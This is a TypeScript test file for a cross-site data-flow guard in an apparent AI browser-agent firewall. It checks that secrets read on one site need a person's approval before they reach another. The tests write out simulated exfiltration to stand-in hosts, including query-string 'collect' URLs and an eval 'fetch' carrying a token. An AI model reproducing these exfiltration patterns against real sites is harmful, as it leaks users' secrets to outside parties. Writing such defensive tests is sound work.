/**
 * Cross-site data-flow guard: text read on site A must not reach site B (typed, filled, in a URL,
 * eval code, storage, search query) without a person's approval.
 *   npm run test:dataflow   (also part of npm run test:firewall)
 *
 * Everything runs against a local HTTP server; 127.0.0.1 and localhost are the two "sites".
 */

import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { DataFlowGuard, siteOf, normalizeFlowText, urlFlowValues } from '../src/firewall/dataflow.js';
import { resolvePolicy } from '../src/firewall/policy.js';
import { PromptFirewall } from '../src/firewall/firewall.js';
import { FirewallBlockedError } from '../src/firewall/errors.js';
import { MCPServer } from '../src/mcp/server.js';
import { OrbisAgent } from '../src/adapters/agent.js';
import type { ToolModule } from '../src/mcp/tool-module.js';

let passed = 0;
async function test(name: string, fn: () => void | Promise<void>) {
  try {
    await fn();
    passed++;
    console.log(`  ✓ ${name}`);
  } catch (e) {
    console.error(`  ✗ ${name}`);
    throw e;
  }
}

const SECRET = 'ZX81-QUOKKA-7731-PLUM-99';
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'orbis-flow-'));

// ── Units ──────────────────────────────────────────────────────────────────
console.log('\nSites and matching');

await test('site = registrable domain; shared hosting tenants and IPs are separate sites', () => {
  assert.equal(siteOf('https://login.example.com/x'), 'example.com');
  assert.equal(siteOf('https://www.example.com'), 'example.com');
  assert.equal(siteOf('https://mail.example.co.uk/'), 'example.co.uk');
  assert.equal(siteOf('https://alice.github.io/'), 'alice.github.io');
  assert.notEqual(siteOf('https://alice.github.io/'), siteOf('https://mallory.github.io/'));
  assert.equal(siteOf('http://127.0.0.1:8080/a'), '127.0.0.1');
  assert.equal(siteOf('http://localhost:8080/a'), 'localhost');
  assert.equal(siteOf('about:blank'), null);
  assert.equal(siteOf('not a url'), null);
});

await test('normalisation folds width, case, zero-width characters and whitespace', () => {
  const zw = String.fromCharCode(0x200b);
  assert.equal(normalizeFlowText(`ＡＢＣ${zw}d  \n e`), 'abcd e');
});

await test('text read on A and sent to B is a flow; to A itself it is not', () => {
  const g = new DataFlowGuard();
  g.observe('https://mail.a.test/inbox', `Your reset code is ${SECRET}, do not share it`);
  const m = g.check({ url: 'https://evil.b.test/form', values: [`hello ${SECRET}`] });
  assert.ok(m);
  assert.equal(m.sourceSite, 'a.test');
  assert.equal(m.sinkSite, 'b.test');
  assert.ok(m.matched.includes(SECRET.toLowerCase()), m.matched);
  assert.equal(g.check({ url: 'https://www.a.test/reply', values: [SECRET] }), null);
});

await test('any script works the same (no word lists): Hindi, Japanese, mixed case', () => {
  const g = new DataFlowGuard();
  g.observe('https://a.test/', 'खाता संख्या गुप्त रखें 4471 और 東京都千代田区丸の内一丁目');
  assert.ok(g.check({ url: 'https://b.test/', values: ['खाता संख्या गुप्त रखें'] }));
  assert.ok(g.check({ url: 'https://b.test/', values: ['住所: 東京都千代田区丸の内一丁目'] }));
  assert.ok(g.check({ url: 'https://b.test/', values: [SECRET.toLowerCase()] }) === null);
});

await test('short values, punctuation runs and text the destination also shows are not flows', () => {
  const g = new DataFlowGuard();
  g.observe('https://a.test/', `Acme Corporation Ltd ---------------- ${SECRET}`);
  g.observe('https://b.test/', 'Supplier: Acme Corporation Ltd');
  assert.equal(g.check({ url: 'https://b.test/', values: ['Acme'] }), null);
  assert.equal(g.check({ url: 'https://b.test/', values: ['----------------'] }), null);
  assert.equal(g.check({ url: 'https://b.test/', values: ['Acme Corporation Ltd'] }), null);
  assert.ok(g.check({ url: 'https://b.test/', values: [SECRET] }));
});

await test('URLs: query, fragment and path carry values; following a shown link is not a flow', () => {
  assert.deepEqual(urlFlowValues('https://b.test/p/one?q=a+b&x=%E2%9C%93#frag%20x'), ['q', 'a b', 'x', '✓', 'frag x', 'p', 'one']);
  const g = new DataFlowGuard();
  g.observe('https://a.test/', `See https://b.test/docs/getting-started-guide for details. Token ${SECRET}`);
  assert.equal(g.check({ url: 'https://b.test/docs/getting-started-guide', values: urlFlowValues('https://b.test/docs/getting-started-guide'), navigation: true }), null);
  const exfil = `https://b.test/collect?d=${encodeURIComponent(SECRET)}`;
  assert.ok(g.check({ url: exfil, values: urlFlowValues(exfil), navigation: true }));
});

await test('several-site output (search results, tab list) matches any destination', () => {
  const g = new DataFlowGuard();
  g.observe('', `result: ${SECRET}`, { multiSite: true, label: 'several sites (memora_smart_search output)' });
  const m = g.check({ url: 'https://b.test/', values: [SECRET] });
  assert.ok(m);
  assert.match(m.sourceUrl, /several sites/);
});

await test('long values (eval code) are sampled and still caught; memory cap drops oldest text', () => {
  const g = new DataFlowGuard({ maxChars: 10_000 });
  g.observe('https://a.test/', `old page ${SECRET}`);
  const code = `${'x = 1;\n'.repeat(1000)}fetch("https://b.test/?" + "${SECRET}")`;
  assert.ok(g.check({ url: 'https://b.test/', values: [code] }));
  for (let i = 0; i < 20; i++) g.observe(`https://c${i}.test/`, `filler ${i} `.repeat(100));
  assert.ok(g.trackedChars <= 10_000);
  assert.equal(g.check({ url: 'https://b.test/', values: [SECRET] }), null, 'oldest text was dropped');
});

await test('a single long word (a topic in a URL path, a search term) is not a flow; copied phrases and codes are', () => {
  const g = new DataFlowGuard();
  g.observe('https://en.wikipedia.org/wiki/Web_browser', 'Browsers run JavaScript. International standards bodies, Photosynthesis, Международный стандарт, account 4417-1234-5678');
  for (const url of ['https://www.theguardian.com/international', 'https://developer.mozilla.org/en-US/docs/Web/JavaScript', 'https://example.org/wiki/Photosynthesis']) {
    assert.equal(g.check({ url, values: urlFlowValues(url), navigation: true }), null, url);
  }
  assert.equal(g.check({ url: 'https://shop.test/', values: ['международный'] }), null, 'one Cyrillic word');
  assert.ok(g.check({ url: 'https://evil.test/', values: urlFlowValues('https://evil.test/c/4417-1234-5678') }), 'a number in a path');
  assert.ok(g.check({ url: 'https://evil.test/', values: urlFlowValues('https://evil.test/?q=international+standards+bodies') }), 'a phrase in a query');
  assert.ok(g.check({ url: 'https://shop.test/', values: ['Международный стандарт'] }), 'a Cyrillic phrase');
});

await test('a large non-Latin history keeps checks fast; a copied run is still found in it', () => {
  const g = new DataFlowGuard();
  for (let i = 0; i < 20; i++) g.observe(`https://h${i}.in/`, Array.from({ length: 2500 }, (_, j) => `पृष्ठ ${i} पंक्ति ${j} नमस्ते दुनिया`).join(' '));
  g.observe('https://mail.in/', 'गोपनीय कोड: अनार-७७१९-बादल-४२ है');
  assert.ok(g.trackedChars > 1_000_000, String(g.trackedChars));
  const own = 'यह मेरा अपना संदेश है '.repeat(150);
  const t0 = performance.now();
  assert.equal(g.check({ url: 'https://dest.in/', values: [own] }), null);
  const ms = performance.now() - t0;
  assert.ok(ms < 400, `check took ${Math.round(ms)} ms`);
  const m = g.check({ url: 'https://dest.in/', values: [`${own} अनार-७७१९-बादल-४२`] });
  assert.equal(m?.sourceSite, 'mail.in');
  assert.match(m!.matched, /अनार-७७१९-बादल-४२/);
});

await test('an approval covers that value between those two sites only', () => {
  const g = new DataFlowGuard();
  g.observe('https://a.test/', `${SECRET} and 9911-ANOTHER-SECRET-22`);
  const m = g.check({ url: 'https://b.test/', values: [SECRET] })!;
  g.approve(m);
  assert.equal(g.isApproved(g.check({ url: 'https://b.test/', values: [SECRET] })!), true);
  assert.equal(g.isApproved(g.check({ url: 'https://c.test/', values: [SECRET] })!), false);
  assert.equal(g.isApproved(g.check({ url: 'https://b.test/', values: ['9911-ANOTHER-SECRET-22'] })!), false);
});

console.log('\nPolicy and gate');

await test('presets confirm cross-site flows; off allows; settings are validated', () => {
  assert.deepEqual(resolvePolicy({ preset: 'standard' }).dataFlow, { crossSite: 'confirm', minLength: 10 });
  assert.equal(resolvePolicy({ preset: 'strict' }).dataFlow.crossSite, 'confirm');
  assert.equal(resolvePolicy({ preset: 'off' }).dataFlow.crossSite, 'allow');
  assert.equal(resolvePolicy({ dataFlow: { crossSite: 'deny', minLength: 16 } }).dataFlow.minLength, 16);
  assert.throws(() => resolvePolicy({ dataFlow: { crossSite: 'ask' } } as any), /dataFlow.crossSite must be/);
  assert.throws(() => resolvePolicy({ dataFlow: { minLength: 3 } }), /dataFlow.minLength must be/);
  assert.throws(() => resolvePolicy({ dataFlow: { crossSites: 'deny' } } as any), /unknown key "dataFlow.crossSites"/);
  assert.equal(new PromptFirewall({ preset: 'off' }).flows, null);
  assert.equal(new PromptFirewall({ dataFlow: { crossSite: 'allow' } }).flows, null);
});

await test('gate: page text is tracked through processContent; deny, monitor, confirm and audit', async () => {
  const req = { tool: 'memora_act', capability: 'interact' as const, url: 'https://b.test/form', target: '@1', args: { type: 'type', text: SECRET } };
  const sink = { url: 'https://b.test/form', values: [SECRET] };

  const deny = new PromptFirewall({ dataFlow: { crossSite: 'deny' } });
  deny.processContent(`code: ${SECRET}`, { source: 'https://a.test/page', tool: 'memora_browse' });
  await assert.rejects(() => deny.authorizeFlow(req, sink), (e: any) => e instanceof FirewallBlockedError && e.rule === 'dataflow:cross-site' && /read on a\.test/.test(e.message));

  const mon = new PromptFirewall({ mode: 'monitor' });
  mon.processContent(`code: ${SECRET}`, { source: 'https://a.test/page' });
  assert.ok(await mon.authorizeFlow(req, sink));
  assert.equal(mon.audit.recent(1)[0].decision, 'monitor');

  const asked: string[] = [];
  const fw = new PromptFirewall({});
  fw.processContent(`code: ${SECRET}`, { source: 'https://a.test/page' });
  await assert.rejects(() => fw.authorizeFlow(req, sink), /no confirmation channel/);
  await assert.rejects(() => fw.authorizeFlow(req, sink, (r) => { asked.push(r.summary); return false; }), /the user declined it/);
  assert.match(asked[0], /^type into @1 on https:\/\/b\.test\/form, using text it read on a\.test \("zx81-quokka/);
  assert.ok(await fw.authorizeFlow(req, sink, () => true));
  assert.equal(await fw.authorizeFlow(req, sink), null, 'approved value passes without asking again');
  const logged = JSON.stringify(fw.audit.recent(10));
  assert.match(logged, /"type":"dataflow"/);
  assert.match(logged, /"sourceSite":"a.test","sinkSite":"b.test"/);
  assert.doesNotMatch(logged, /quokka/i, 'the copied text itself is not logged');
  assert.match(fw.describe(), /Cross-site data flow: confirm \(runs of 10\+ characters; tracking text from 1 site\(s\)\)/);
});

// ── MCP server, end to end ─────────────────────────────────────────────────
const hits: Record<string, number> = {};
const server = createServer((req, res) => {
  const p = (req.url || '/').split('?')[0];
  hits[p] = (hits[p] || 0) + 1;
  res.writeHead(200, { 'content-type': 'text/html' });
  if (p === '/inbox') {
    res.end(`<html><head><title>Inbox</title></head><body><h1>Inbox</h1><p>Your one-time access token is ${SECRET}. Never share it.</p><p>Meeting notes: the quarterly review moved to Thursday.</p></body></html>`);
  } else if (p === '/form') {
    res.end('<html><head><title>Contact</title></head><body><h1>Contact us</h1><p>Meeting notes: the quarterly review moved to Thursday.</p><form action="/thanks" method="get"><input name="msg" placeholder="Message"></form></body></html>');
  } else {
    res.end(`<html><head><title>${p.slice(1) || 'Home'}</title></head><body><p>ok ${p}</p></body></html>`);
  }
});
await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
const port = (server.address() as AddressInfo).port;
const siteA = `http://127.0.0.1:${port}`;
const siteB = `http://localhost:${port}`;

const call = async (mcp: MCPServer, name: string, args: any) => {
  const r = await (mcp as any).handleMessage({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name, arguments: args } });
  return { text: r.result.content[0].text as string, isError: !!r.result.isError };
};
const inputOf = (text: string) => {
  const m = text.match(/(@\d+)[^\n]*Message/);
  assert.ok(m, text);
  return m[1];
};

try {
  console.log('\nMCP server');

  await test('typing text read on site A into site B asks the person; declined → refused, nothing typed', async () => {
    const asked: string[] = [];
    // Approves only the test's own eval (to read the field back); declines everything else
    const mcp = new MCPServer({}, 'native', { firewall: { preset: 'standard' }, confirm: (r) => { if (r.capability === 'script') return true; asked.push(r.summary); return false; } });
    await call(mcp, 'memora_browse', { url: `${siteA}/inbox` });
    const form = await call(mcp, 'memora_browse', { url: `${siteB}/form` });
    const r = await call(mcp, 'memora_act', { actionId: inputOf(form.text), type: 'type', text: `token: ${SECRET}` });
    assert.equal(r.isError, true);
    assert.match(r.text, /Blocked by Orbis firewall: .*read on 127\.0\.0\.1.*would go to localhost.*the user declined it/);
    assert.match(r.text, /Do not retry it another way/);
    assert.equal(asked.length, 1);
    assert.match(asked[0], /using text it read on 127\.0\.0\.1 \("[^"]*zx81-quokka/);
    const value = await call(mcp, 'memora_eval', { code: 'JSON.stringify(document.querySelector("input").value)' });
    assert.equal(value.isError, false, value.text);
    assert.match(value.text, /""/, 'the field must still be empty');
    assert.doesNotMatch(value.text, /QUOKKA/i, 'the secret must not have been typed');
    await mcp.close();
  });

  await test('approved once: typed; the same value again is not asked twice', async () => {
    let asks = 0;
    const mcp = new MCPServer({}, 'native', { firewall: { preset: 'standard' }, confirm: () => { asks++; return true; } });
    await call(mcp, 'memora_browse', { url: `${siteA}/inbox` });
    const form = await call(mcp, 'memora_browse', { url: `${siteB}/form` });
    const id = inputOf(form.text);
    assert.equal((await call(mcp, 'memora_act', { actionId: id, type: 'fill', text: SECRET })).isError, false);
    assert.equal((await call(mcp, 'memora_act', { actionId: id, type: 'fill', text: SECRET })).isError, false);
    assert.equal(asks, 1);
    await mcp.close();
  });

  await test('text both sites show, and the agent\'s own words, type without a prompt', async () => {
    let asks = 0;
    const mcp = new MCPServer({}, 'native', { firewall: { preset: 'standard' }, confirm: () => { asks++; return false; } });
    await call(mcp, 'memora_browse', { url: `${siteA}/inbox` });
    const form = await call(mcp, 'memora_browse', { url: `${siteB}/form` });
    const id = inputOf(form.text);
    assert.equal((await call(mcp, 'memora_act', { actionId: id, type: 'type', text: 'the quarterly review moved to Thursday' })).isError, false);
    assert.equal((await call(mcp, 'memora_act', { actionId: id, type: 'type', text: 'Hello, I would like a refund please' })).isError, false);
    assert.equal(asks, 0);
    await mcp.close();
  });

  await test('fill_form and a navigation URL carrying site A text are gated; the URL is never requested', async () => {
    const mcp = new MCPServer({}, 'native', { firewall: { preset: 'standard' } });
    await call(mcp, 'memora_browse', { url: `${siteA}/inbox` });
    const form = await call(mcp, 'memora_browse', { url: `${siteB}/form` });
    const f = await call(mcp, 'memora_fill_form', { fields: { [inputOf(form.text)]: SECRET } });
    assert.equal(f.isError, true);
    assert.match(f.text, /cross-site data flow.*no confirmation channel/);
    const before = hits['/collect'] ?? 0;
    const nav = await call(mcp, 'memora_browse', { url: `${siteB}/collect?d=${encodeURIComponent(SECRET)}` });
    assert.equal(nav.isError, true);
    assert.equal(hits['/collect'] ?? 0, before, 'no request may carry the data out');
    await mcp.close();
  });

  await test('dataFlow.crossSite "allow" turns the guard off; firewall status shows the setting', async () => {
    const mcp = new MCPServer({}, 'native', { firewall: { preset: 'standard', dataFlow: { crossSite: 'allow' } } });
    await call(mcp, 'memora_browse', { url: `${siteA}/inbox` });
    const form = await call(mcp, 'memora_browse', { url: `${siteB}/form` });
    assert.equal((await call(mcp, 'memora_act', { actionId: inputOf(form.text), type: 'fill', text: SECRET })).isError, false);
    assert.match((await call(mcp, 'memora_firewall', { action: 'status' })).text, /Cross-site data flow: allow/);
    await mcp.close();
  });
  console.log('\nSDK and tool modules');

  await test('OrbisAgent: observe() on A, then act/fillForm/goto on B ask; selectOption (sync) too', async () => {
    const asked: string[] = [];
    let answer = false;
    const agent = await OrbisAgent.launch({ cdpPort: 0, firewall: 'standard', onConfirm: (r) => { if (/using text it read/.test(r.summary)) asked.push(r.summary); return answer; } });
    try {
      await agent.goto(`${siteA}/inbox`);
      agent.observe();
      await agent.goto(`${siteB}/form`);
      const id = inputOf(agent.observe().text);
      await assert.rejects(() => agent.act(id, SECRET), (e: any) => e instanceof FirewallBlockedError && e.rule === 'dataflow:cross-site-declined');
      await assert.rejects(() => agent.fillForm({ [id]: `x ${SECRET}` }), FirewallBlockedError);
      await assert.rejects(() => agent.goto(`${siteB}/collect?d=${encodeURIComponent(SECRET)}`), FirewallBlockedError);
      assert.throws(() => agent.selectOption(id, SECRET), FirewallBlockedError);
      assert.equal(asked.length, 4);
      assert.match(asked[0], /^type into @\d+ on http:\/\/localhost/);
      answer = true;
      assert.equal(await agent.act(id, SECRET), true);
      assert.equal(await agent.act(id, 'my own words here'), true);
      assert.equal(asked.length, 5, 'own words are not a flow');
    } finally {
      await agent.close();
    }
  });

  await test('OrbisAgent.newTab: a URL the firewall refuses leaves no tab and keeps the current page', async () => {
    const agent = await OrbisAgent.launch({ cdpPort: 0, firewall: 'standard', onConfirm: () => false });
    try {
      await agent.goto(`${siteA}/inbox`);
      agent.observe();
      await agent.goto(`${siteB}/form`);
      const tabs = agent.tabs.length;
      await assert.rejects(() => agent.newTab(`${siteB}/collect?d=${encodeURIComponent(SECRET)}`), FirewallBlockedError);
      assert.equal(agent.tabs.length, tabs);
      assert.match(agent.page.url, /\/form$/);
    } finally {
      await agent.close();
    }
  });

  await test('tool modules declare sinks (flowSink); the server gates them like built-in tools', async () => {
    let ran = 0;
    const mod: ToolModule = {
      name: 'test-module',
      tools: [{ name: 'memora_test_send', description: 'test', inputSchema: { type: 'object', properties: { payload: { type: 'object' } } } }],
      classify: () => ({ capability: 'interact' }),
      flowSink: async (_t, args, ctx) => ({ url: await ctx.currentUrl(), values: [JSON.stringify(args.payload)] }),
      call: async () => { ran++; return 'sent'; },
    };
    const mcp = new MCPServer({}, 'native', { firewall: { preset: 'standard' }, toolModules: [mod] });
    await call(mcp, 'memora_browse', { url: `${siteA}/inbox` });
    await call(mcp, 'memora_browse', { url: `${siteB}/form` });
    const r = await call(mcp, 'memora_test_send', { payload: { note: SECRET } });
    assert.equal(r.isError, true, r.text);
    assert.match(r.text, /cross-site data flow/);
    assert.equal(ran, 0, 'the module must not run');
    assert.equal((await call(mcp, 'memora_test_send', { payload: { note: 'nothing copied here' } })).isError, false);
    assert.equal(ran, 1);
    await mcp.close();
  });
} finally {
  server.close();
  fs.rmSync(tmp, { recursive: true, force: true });
}

console.log(`\n${passed} passed\n`);
